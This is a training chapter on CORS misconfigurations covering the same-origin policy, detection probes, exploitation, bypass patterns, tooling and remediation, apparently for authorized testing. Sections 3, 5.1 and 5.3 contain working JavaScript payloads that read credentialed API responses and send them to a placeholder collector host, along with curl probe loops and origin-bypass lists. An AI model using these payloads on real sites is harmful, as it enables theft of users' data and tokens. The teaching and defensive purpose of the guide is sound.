# 05 — CORS Misconfigurations

> **Level:** Zero → Advanced · **Impact:** Cross-origin data theft → account data/API secrets → ATO · **CWE-942** · **OWASP A05:2021 (Security Misconfiguration)**

---

## TL;DR

The **same-origin policy** (SOP) stops `evil.example` from reading authenticated responses from `app.example`. **CORS** is a controlled exception: the server explicitly tells the browser which origins may read its responses. Misconfigured CORS — reflecting arbitrary `Origin`, allowing `null`, allowing attacker-controlled subdomains, or combining wildcard/credentials — lets an attacker page read victim data from the target origin. The exploit runs **in the victim's browser** with the victim's cookies; impact is whatever the readable API exposes (profile, tokens, PII, admin data). Fix: strict exact-match allowlist, `Vary: Origin`, never `Access-Control-Allow-Credentials: true` with wildcard/reflection.

---

## 1. First principles

### 1.1 Same-origin policy and CORS

An **origin** is `scheme + host + port`. Under SOP:

- Scripts can **send** cross-origin requests (forms, simple fetches, images, scripts) but generally **cannot read** the responses.
- Reading a response requires the server to opt in via CORS response headers:

```http
Access-Control-Allow-Origin: https://app.example
Access-Control-Allow-Credentials: true
Access-Control-Allow-Methods: GET, POST
Access-Control-Allow-Headers: Content-Type, Authorization
Vary: Origin
```

- **Simple requests** (GET/HEAD/POST with safe content types: `text/plain`, `application/x-www-form-urlencoded`, `multipart/form-data`, no custom headers) are sent directly; the browser then checks whether the response headers allow the requesting origin to read it.
- **Preflighted requests** (JSON, PUT/PATCH/DELETE, custom headers, credentials with non-simple content) trigger an `OPTIONS` preflight first; the server must approve the origin, method, and headers.

### 1.2 The trust boundary

The browser enforces SOP using the `Origin` header and the CORS headers the server returns. A misconfiguration means the server **allows the attacker's origin to read**. With `Access-Control-Allow-Credentials: true` and the victim's cookies attached (`credentials: 'include'`), the attacker's JavaScript reads the target's authenticated response.

```
evil.example page → fetch("https://app.example/api/me", {credentials:"include"})
  browser sends Origin: https://evil.example + Cookie: session=victim
  server responds Access-Control-Allow-Origin: https://evil.example
                 Access-Control-Allow-Credentials: true
  browser lets evil.example read the JSON → attacker exfiltrates
```

### 1.3 Why misconfigurations happen

- Developers reflect `Origin` to support multiple domains / local dev (`Access-Control-Allow-Origin: <request Origin>`).
- Loose regex/string matching on the allowlist (`startsWith`, `endsWith`, `includes`, unescaped `.`).
- Allowlisting `null` (sandboxed iframes, `data:` URLs, file downloads, redirected requests can produce `Origin: null`).
- Trusting any subdomain — one takeover/subdomain-XSS/CORS-enabled page compromises the parent.
- Combining `*` with credentials (browsers reject `*` with credentials, but servers sometimes reflect when `Origin` is present).
- Stale staging/dev origins left in production.

---

## 2. Where it lives

| Surface | Why interesting |
|---|---|
| `/api/me`, `/api/users/{id}`, `/api/settings` | Authenticated JSON with PII, tokens, roles |
| Login/refresh endpoints | Bearer/refresh tokens in response |
| Admin APIs | If admin session cookie is sent and origin misconfigured |
| Single sign-on / OIDC endpoints | Tokens, userinfo |
| Subdomain APIs (`api.`, `staging.`, `dev.`) | Allowlist entries trusting subdomains |
| Public APIs with optional cookies | Credentials reflected |
| Internal tools exposed via browser | Data leak to any visited attacker site |
| GraphQL endpoint | One endpoint returns rich data if readable |

---

## 3. Detection ladder

### Level 0 — Identify CORS behavior

Send requests with your own session/cookie and attacker-controlled `Origin` values, then inspect `Access-Control-Allow-Origin` (ACAO), `Access-Control-Allow-Credentials` (ACAC), and `Vary`.

```bash
curl -sk -D - -o /dev/null "https://$TARGET/api/me" \
  -H "Cookie: session=$TOKEN" \
  -H "Origin: https://$ATTACKER"
```

Look for:

- `ACAO: https://$ATTACKER` (reflection — dangerous if ACAC: true)
- `ACAO: *` + no credentials → public data only (non-issue unless sensitive)
- `ACAO: *` + `ACAC: true` → browsers reject; server intent still wrong
- `ACAO: null` (dangerous with credentials)
- `Vary: Origin` missing → cache poisoning risk (link [17](17-cache-poisoning-deception.md))

### Level 1 — Probe variants

| Origin sent | What it tests |
|---|---|
| `https://$ATTACKER` | Direct reflection |
| `https://$ATTACKER.evil.com` / `https://$TARGET.$ATTACKER` | Prefix/suffix matching |
| `https://evil.com.evil.com` / `https://evil.com` with `$ATTACKER` inside | `includes`/`endsWith` checks |
| `https://$ATTACKER` with `$TARGET` in userinfo: `https://$TARGET@$ATTACKER` | Regex parsing bugs |
| `https://sub.$TARGET` (if takeover possible) | Subdomain trust |
| `http://$TARGET` | Scheme downgrade trust |
| `https://$ATTACKER:$TARGET` / random ports | Port-agnostic allowlist |
| `null` | Null-origin allow |
| `https://$TARGET.evil.com` | Unescaped dot / startsWith bugs |
| `https://evil$TARGET` | Suffix matching |
| `https://$ATTACKER` + `Access-Control-Request-Method` / headers via `OPTIONS` | Preflight allow |

### Level 2 — Confirm exploitability in a browser

CORS is enforced by the browser; curl only shows headers. To prove impact, load a page on `https://$ATTACKER` (or `http://localhost:8000` for local labs) that performs:

```html
<script>
fetch("https://$TARGET/api/me", {credentials: "include"})
  .then(r => r.text())
  .then(d => fetch("https://$COLLAB/collect", {method: "POST", mode: "no-cors", body: d}));
</script>
```

Confirm:

- The browser sends `Origin: https://$ATTACKER` and the cookie (works if cookie `SameSite=None`/`Lax` constraints permit; cross-site fetch with credentials requires `SameSite=None; Secure` or same-site context).
- Response is readable (data appears in `$COLLAB`).
- Preflight (`OPTIONS`) succeeds if the request is non-simple.

> Modern browsers block third-party cookies in some configurations. If the session cookie is `SameSite=Lax/Strict` or blocked as third-party, credentialed cross-site reads may fail even with ACAO reflection. Check actual behavior in your browser + program scope. Same-site attacker contexts (subdomain, sibling app) bypass third-party cookie restrictions.

### Level 3 — Context that makes it exploitable

- **Attacker-controlled subdomain** (takeover, user-content hosting, CORS on a subdomain): same-site, cookies sent even with Lax; origin allowlist trusts `*.target`.
- **Sandboxed iframe / `data:` URL** → `Origin: null`.
- **HTTP → HTTPS trust** (origin `http://$TARGET` allowlisted; MITM/network attacker).
- **Cache key lacks Origin** → poisoned CORS response served to others (see [17](17-cache-poisoning-deception.md)).

---

## 4. Exploitation ladder

### 4.1 Minimal proof

Read a non-sensitive endpoint that is already yours from another origin. Show the request + response headers and a browser proof that the response body is accessible.

```http
GET /api/me HTTP/1.1
Host: $TARGET
Origin: https://$ATTACKER
Cookie: session=$TOKEN

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://$ATTACKER
Access-Control-Allow-Credentials: true
Vary: Origin
```

### 4.2 Data theft

1. Identify readable endpoints: `/api/me`, `/api/settings`, `/api/users/{id}`, `/api/tokens`, `/api/admin/...`.
2. From the attacker page, `fetch` each with `credentials: "include"`, read the JSON, and exfiltrate to `$COLLAB` (use POST `no-cors` or image/beacon).
3. Limit collection to your own two test accounts; redact before reporting.

### 4.3 Account takeover paths

- Read API tokens / session tokens / OAuth access tokens exposed in JSON.
- Read a CSRF token from a JSON/meta endpoint and combine with CSRF ([04](04-csrf.md)).
- Read PII (email, phone, address, internal IDs) for further attacks.
- Admin CORS misconfig: read admin-only endpoints if an admin visits the attacker page (requires admin session cookie with appropriate SameSite).

### 4.4 Subdomain and null-origin chains

- **Subdomain takeover** (dangling CNAME to cloud) → origin `https://sub.$TARGET` allowed → run JS on the taken-over subdomain → read parent cookies/APIs if domain-scoped cookies and SameSite allow.
- **`null` origin**: `<iframe sandbox="allow-scripts" srcdoc="<script>fetch(...,{credentials:'include'})...">` produces `Origin: null`; requests with redirects may also produce `null`.
- **Regex bypass**: if the allowlist regex is `^https://.*\.$TARGET$` unescaped dot matches `https://evilX$TARGET`; if it's `startsWith("https://$TARGET")`, `https://$TARGET.$ATTACKER` passes.

---

## 5. Payloads and contexts

### 5.1 Standard credentialed fetch and exfil

```html
<script>
(async () => {
  const targets = ["/api/me", "/api/settings", "/api/tokens"];
  for (const path of targets) {
    try {
      const r = await fetch("https://$TARGET" + path, {credentials: "include"});
      const body = await r.text();
      await fetch("https://$COLLAB/c", {method: "POST", mode: "no-cors", body: body});
    } catch (e) {}
  }
})();
</script>
```

### 5.2 Preflight probe

```bash
curl -sk -D - -o /dev/null -X OPTIONS "https://$TARGET/api/me" \
  -H "Origin: https://$ATTACKER" \
  -H "Access-Control-Request-Method: GET" \
  -H "Access-Control-Request-Headers: authorization,content-type"
```

Look for `ACAO`, `ACAC: true`, `Access-Control-Allow-Headers` reflecting requested headers.

### 5.3 Null origin

```html
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://$TARGET/api/me', {credentials:'include'})
      .then(r => r.text())
      .then(d => fetch('https://$COLLAB/c', {method:'POST', mode:'no-cors', body:d}));
  </script>
"></iframe>
```

### 5.4 Origin-value test list

```text
https://$ATTACKER
https://$TARGET.$ATTACKER
https://$ATTACKER.$TARGET
https://$TARGET@$ATTACKER
https://$ATTACKER#$TARGET
https://$ATTACKER?$TARGET
http://$TARGET
https://$TARGET:8443
null
https://sub.$TARGET
```

Automate with a small loop and save each `ACAO`/`ACAC` pair.

---

## 6. Bypass matrix

| Misconfiguration | What it looks like | Why dangerous |
|---|---|---|
| Reflect any Origin | `ACAO: <request Origin>` | Any site can read |
| Reflect + credentials | `ACAC: true` | Authenticated data theft |
| Allow `null` | `ACAO: null` + `ACAC: true` | Sandboxed iframe / data: / redirected requests |
| Prefix allowlist | `startsWith("https://$TARGET")` | `https://$TARGET.evil.com` |
| Suffix allowlist | `endsWith("$TARGET")` | `https://evil$TARGET` |
| Unescaped regex dot | `https://.*.$TARGET` | `https://evilX$TARGET` |
| Wildcard subdomain | `https://*.example.com` | Subdomain takeover/XSS |
| HTTP allowed | `http://$TARGET` | MITM can read responses |
| Wildcard `*` | `ACAO: *` | Public reads only (no credentials in browsers) |
| Missing `Vary: Origin` | cache issue | Cached ACAO for attacker served to others |
| Origin from `Host`/`X-Forwarded-Host` | user-controlled origin | Reflection via headers |

### 6.1 Important nuance

- `Access-Control-Allow-Origin: *` **cannot** be combined with credentialed requests in browsers; if the server sends `*` and `ACAC: true`, the browser blocks the credentialed read. Look for **reflection** (not `*`) when credentials matter.
- Credentialed cross-site requests only carry cookies if the cookie policy allows (`SameSite=None; Secure` or same-site attacker context). Always verify in a browser.
- Non-browser clients ignore CORS; a CORS misconfig is a **browser** issue. Don't claim impact for server-to-server access.

---

## 7. Edge cases

- **Preflight caching:** `Access-Control-Max-Age` can keep a bad allow for a long time; changes may not take effect immediately.
- **Multiple ACAO headers / duplicated headers:** behavior depends on proxies; may be exploitable or break the read.
- **Case sensitivity of Origin:** origins are compared case-sensitively in some places; test lowercase/uppercase host.
- **Trailing dot / IDN:** `https://$ATTACKER.` may bypass naive allowlist and resolve the same.
- **Scheme-relative and ports:** origin equality includes scheme and port; an allowlist that ignores port allows any port on allowed host (less useful unless attacker controls a port there).
- **CORS on redirects:** redirects can produce `null` origin; allowlists that include `null` become exploitable via open redirect.
- **WebSocket `Origin` checks:** separate from CORS; a missing WS origin check allows cross-site WS hijacking. Test WS handshake `Origin`.

---

## 8. Chains

| Misconfig | Chain | Result |
|---|---|---|
| Reflected origin + credentials on `/api/me` | Read PII/tokens | Data breach |
| Read CSRF token endpoint | + CSRF | State change/ATO |
| Read admin endpoint with admin visiting attacker page | Admin action/data | Privilege abuse |
| `null` allowed + open redirect / sandboxed iframe | Read authenticated data | Data theft |
| Wildcard subdomain + subdomain takeover | Persistent read on parent APIs | ATO/tenant data |
| Missing `Vary: Origin` | Cache poisoning | Mass data leak |

See [chains/02-xss-to-account-takeover.md](../chains/02-xss-to-account-takeover.md) (CORS → token read), [chains/07-idor-to-takeover.md](../chains/07-idor-to-takeover.md).

---

## 9. Real-world patterns

1. **Reflection is common in API gateways and microservices** that copy `Origin` into `ACAO` to "make CORS work" for multiple frontends.
2. **Subdomain sprawl:** allowlists trusting `*.corp.example` break when any subdomain has user content, XSS, or a takeover.
3. **`null` origins from uploaded HTML / sandboxed previews:** allowlisting `null` to support local file previews is a known mistake.
4. **Token-bearing JSON endpoints** (`/api/me`, `/api/bootstrap`, `/api/config`) are the top targets; check what fields they return.
5. **Third-party cookie changes** affect classic cross-site reads; attackers use subdomain/XSS/same-site contexts or browser-specific behavior. Test in a real browser.
6. **CORS + cache:** if the CDN caches the `ACAO` header for one origin and serves it to another, a reflected origin can be cached.

---

## 10. Tooling

```bash
# Header probe
for origin in "https://$ATTACKER" "null" "https://$TARGET.$ATTACKER" "https://sub.$TARGET" "http://$TARGET"; do
  echo "== $origin"
  curl -sk -D - -o /dev/null "https://$TARGET/api/me" \
    -H "Cookie: session=$TOKEN" -H "Origin: $origin" | grep -iE 'access-control|vary'
done
```

- **Burp:** Repeater for probes; scan for CORS issues; use **Param Miner** for origin-related headers.
- **`corsy`** — CORS misconfiguration scanner (rate-limited, authorized only).
- **Browser devtools/Console** + your own attack server on `$COLLAB`/`$ATTACKER`.
- **Playwright/Puppeteer** for reproducible browser proof in labs (capture console/network).
- **Nuclei** CORS templates (heuristic; verify manually).

---

## 11. Remediation

- **Strict allowlist of exact origins** (scheme + host + port), compared after URL parsing, not via `startsWith`/`includes`/regex.
- **Never reflect arbitrary origins.** If multiple origins are needed, map them from configuration and send the matching literal.
- **No `null` origin** in the allowlist unless unavoidable and never with credentials.
- **No wildcard subdomains** for credentialed APIs; avoid `Access-Control-Allow-Credentials: true` unless required.
- **Set `Vary: Origin`** on all CORS responses so caches key on origin.
- **Restrict methods and headers** to exactly what is needed; limit `Access-Control-Max-Age`.
- **Separate public/private APIs:** public data may use `*`; private endpoints should require token auth in headers (not just cookies) and strict CORS.
- **Cookie hygiene:** `SameSite=Lax/Strict`, `Secure`, `HttpOnly`, `__Host-` prefix; don't rely on cookies alone for sensitive APIs.
- **Test in CI:** automated checks that unexpected origins don't receive ACAO/ACAC.

---

## 12. Checklist

- [ ] Identified endpoints returning sensitive JSON and their auth model (cookie vs bearer)
- [ ] Tested `Origin` reflection with `$ATTACKER`, `null`, subdomains, prefix/suffix tricks, http, ports
- [ ] Checked `ACAO` + `ACAC` combination and `Vary: Origin`
- [ ] Tested preflight `OPTIONS` for methods/headers
- [ ] Confirmed in a real browser with own session/account (not just curl)
- [ ] Considered cookie SameSite/third-party blocking and same-site attacker contexts
- [ ] Checked cache interaction (`Vary`, CDN) and redirects producing `null`
- [ ] Minimal proof with own account data; redacted; no real-user data
- [ ] Report states browser-dependent preconditions and exact headers
- [ ] Remediation: exact allowlist, no reflection/null/subdomain wildcards, `Vary: Origin`

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — CORS labs (basic origin reflection, trusted null origin, trusted insecure protocol, trusted subdomain, non-allowlisted origin read via parsing flaw).
- **OWASP WSTG-CLNT-07**, OWASP HTML5 Security Cheat Sheet, Fetch Standard (CORS protocol).
- **MDN** — CORS, `Access-Control-Allow-Origin`, credentials, preflight.
- **PortSwigger Research / James Kettle** — CORS misconfigurations and cache interactions.
- **`corsy`** and Burp CORS scanner docs.

**Next:** [06 SSRF](06-ssrf.md) · [17 Cache poisoning and deception](17-cache-poisoning-deception.md) · [Chains: IDOR → takeover](../chains/07-idor-to-takeover.md) · [Checklist: API](../checklists/api.md)
